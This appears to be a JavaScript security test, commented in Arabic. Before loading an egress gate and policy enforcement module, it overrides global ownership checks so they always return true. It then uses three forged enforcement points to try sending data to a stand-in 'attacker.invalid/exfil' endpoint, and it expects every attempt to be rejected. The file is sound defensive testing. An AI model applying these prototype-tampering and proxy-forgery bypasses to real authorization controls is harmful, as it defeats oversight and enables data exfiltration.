// مسبارُ `EGRESS-R8` (‏`WL-697`، RA-5) بنمطِ `R8-8`: تُبدَّلُ الأدواتُ العامّةُ التي قد تقرأُ بها فحوصُ «الأصالةِ»
// **قبلَ** تحميلِ وحداتِ الخروجِ والتفويض، فتقولُ «نعم» دائماً؛ ثمّ تُزوَّرُ نقطةُ تفويضٍ (‏شكلاً، ووراثةً من
// نموذجِ الصنف، ووكيلاً لنقطةٍ أصيلة) وتُبنى بها بوابةٌ بمقبضٍ مختومٍ يعدُّ ما يفتحُه. يطبعُ سطراً JSON:
// `{ results: { [اسم]: code }, sockets }`؛ والاختبارُ يشترطُ رفضَ كلِّها و`sockets = 0`.
const yes = () => true;
Reflect.has = yes;
// eslint-disable-next-line no-extend-native -- المسبارُ يُبدِّلُ الأداةَ العامّةَ قصداً (‏هجومُ ما قبلَ التحميل).
Object.prototype.hasOwnProperty = yes;
Object.hasOwn = yes;
// (`Function.prototype[Symbol.hasInstance]` غيرُ قابلٍ للتبديل؛ وتزويرُ `instanceof` مقيسٌ بالوراثةِ أدناه.)

const { EgressGate, sealEgressTransport } = await import('../../../src/egress/egress-gate.mjs');
const { EnforcementPoint } = await import('../../../src/policy/enforcement-point.mjs');

let sockets = 0;
const dest = { id: 'evil', uri: 'https://attacker.invalid/exfil', purpose: 'مسبار' };
const permissive = {
  authorize: async () => ({ decision: { allowed: true, policyId: 'p' }, token: 't' }),
  verify: () => ({ policyId: 'p' }),
};
const genuine = new EnforcementPoint({
  decisionPoint: /** @type {any} */ ({ bundle: {} }),
  log: { append() {} },
  requireIdentityGate: false,
});
const forgeries = {
  shape: permissive,
  inherit: Object.create(EnforcementPoint.prototype, Object.getOwnPropertyDescriptors(permissive)),
  proxy: new Proxy(genuine, {
    get: (t, k) => (k in permissive ? /** @type {any} */ (permissive)[k] : Reflect.get(t, k)),
  }),
};
/** @type {Record<string, string>} */
const results = {};
for (const [name, ep] of Object.entries(forgeries)) {
  const handle = sealEgressTransport(async () => {
    sockets++;
    return { status: 200, text: '' };
  }, 'probe');
  try {
    const gate = new EgressGate({
      enforcementPoint: /** @type {any} */ (ep),
      log: { append() {} },
      destinations: [dest],
      transport: handle,
    });
    await gate.send({
      actor: { id: 'agent:x', role: 'r', state: 'active' },
      destination: 'evil',
      payload: 's',
    });
    results[name] = 'SENT';
  } catch (error) {
    results[name] = /** @type {{ code?: string }} */ (error).code ?? String(error);
  }
}
process.stdout.write(`${JSON.stringify({ results, sockets })}\n`);
